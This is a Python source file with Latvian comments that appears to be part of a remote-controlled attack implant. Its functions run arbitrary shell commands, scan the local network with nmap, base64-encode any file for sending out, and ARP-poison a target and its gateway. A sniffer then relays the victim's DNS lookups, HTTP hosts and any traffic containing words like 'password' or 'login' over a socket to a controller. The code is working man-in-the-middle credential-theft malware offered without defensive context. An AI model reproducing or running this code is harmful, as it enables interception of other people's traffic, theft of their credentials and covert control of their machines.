import subprocess
import os
import base64
import time
from scapy.all import Ether, ARP, sendp, sniff, DNSQR, Raw, IP, TCP, srp
from scapy.layers.inet import IP
import threading

NET_INTERFACE = "eth0"
stop_event = threading.Event()
def get_mac(ip):
    try:
        ans, _ = srp(Ether(dst="ff:ff:ff:ff:ff:ff") / ARP(pdst=ip), timeout=3, iface=NET_INTERFACE, verbose=False)
        for _, received in ans:
            return received.hwsrc
    except:
        return None

def run_cmd(command):
    try:
        # Izmantojam errors='replace', lai izvairītos no utf-8 dekodēšanas kļūdām
        return subprocess.check_output(command, shell=True, stderr=subprocess.STDOUT).decode('utf-8', errors='replace')
    except Exception as e:
        return f"[-] Kluda izpildot komandu: {str(e)}"
def netscan(target_ip=None):
    # 1. Atrod subnetu
    ip_info = run_cmd(f"ip -o -f inet addr show {NET_INTERFACE}").split()
    if len(ip_info) < 4: return "[-] Nav IP adreses."

    # Nosaka mērķi
    target = target_ip if target_ip else ip_info[3]
    output_file = "recon_results.txt"

    print(f"[*] Sāku skenēšanu: {target}. Rezultāti būs failā {output_file}")

    # Izpildām nmap un novirzām izvadi uz failu (> zīme)
    # Pievienojam -T4, lai skenēšana būtu nedaudz ātrāka
    cmd = f"sudo nmap -sS -O -sV --top-ports 100 {target} > {output_file}"
    run_cmd(cmd)

    return f"[+] Skenēšana pabeigta! Rezultāti saglabāti: {output_file}"

def get_file(path):
    if os.path.exists(path):
        with open(path, "rb") as f:
            return f"FILE:{os.path.basename(path)}:{base64.b64encode(f.read()).decode()}"
    return "[-] Fails neeksistē."



def scapy_poison(target_ip, gateway_ip):
    target_mac = get_mac(target_ip)
    gateway_mac = get_mac(gateway_ip)
    if not target_mac or not gateway_mac: return

    target_packet = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip)
    gateway_packet = Ether(dst=gateway_mac) / ARP(op=2, pdst=gateway_ip, hwdst=gateway_mac, psrc=target_ip)

    sendp(target_packet, iface=NET_INTERFACE, verbose=False)
    sendp(gateway_packet, iface=NET_INTERFACE, verbose=False)


def poison_loop(target, gateway):
    while not stop_event.is_set():
        scapy_poison(target, gateway)
        time.sleep(2)


def restore_network(target_ip, gateway_ip):
    target_mac = get_mac(target_ip)
    gateway_mac = get_mac(gateway_ip)
    if target_mac and gateway_mac:
        packet = Ether(dst=target_mac) / ARP(op=2, pdst=target_ip, hwdst=target_mac, psrc=gateway_ip, hwsrc=gateway_mac)
        sendp(packet, count=5, iface=NET_INTERFACE, verbose=False)
def get_gateway():
    """Atrod tīkla vārtejas (gateway) IP adresi."""
    try:
        # Izpilda komandu un meklē 'default' maršrutu
        res = subprocess.check_output("ip route show | grep default", shell=True).decode()
        return res.split()[2]
    except Exception:
        return None

def start_sniffing(sock, target_ip):
    def packet_callback(packet):
        try:
            # 1. DNS Pārtveršana (Mājaslapas)
            if packet.haslayer(DNSQR):
                qname = packet[DNSQR].qname.decode('utf-8', errors='ignore')
                # Ignorējam vietējos trokšņus (.local, mDNS)
                if ".local" not in qname and not qname.startswith('_'):
                    msg = f"DATA|{target_ip}|DNS MEKLE: {qname}\n"
                    sock.sendall(msg.encode('utf-8'))

            # 2. HTTP Pārtveršana (Nešifrētas lapas)
            if packet.haslayer(TCP) and packet.haslayer(Raw):
                payload = packet[Raw].load.decode('utf-8', errors='ignore')
                if "Host:" in payload:
                    # Izvelkam tieši Host galveni
                    for line in payload.split("\r\n"):
                        if "Host:" in line:
                            msg = f"DATA|{target_ip}|WEB VIEW: {line}\n"
                            sock.sendall(msg.encode('utf-8'))
                            break
            if packet.haslayer(Raw):
                load = packet[Raw].load.decode('utf-8', errors='ignore')

                # Meklējam tipiskos formas laukus (username, password, login)
                keywords = ["user", "pass", "login", "email", "session", "pword", "username", "password", "text", "textbox"]

                if any(key in load.lower() for key in keywords):
                    # Nosūta pirmos 500 simbolus no pārtvertā teksta uz pulti
                    msg = f"DATA|{target_ip}|IERAKSTĪTS: {load[:500]}\n"
                    sock.sendall(msg.encode('utf-8'))
        except Exception:
            pass

    sniff(iface=NET_INTERFACE, filter=f"host {target_ip}", prn=packet_callback, store=0,
          stop_filter=lambda x: stop_event.is_set())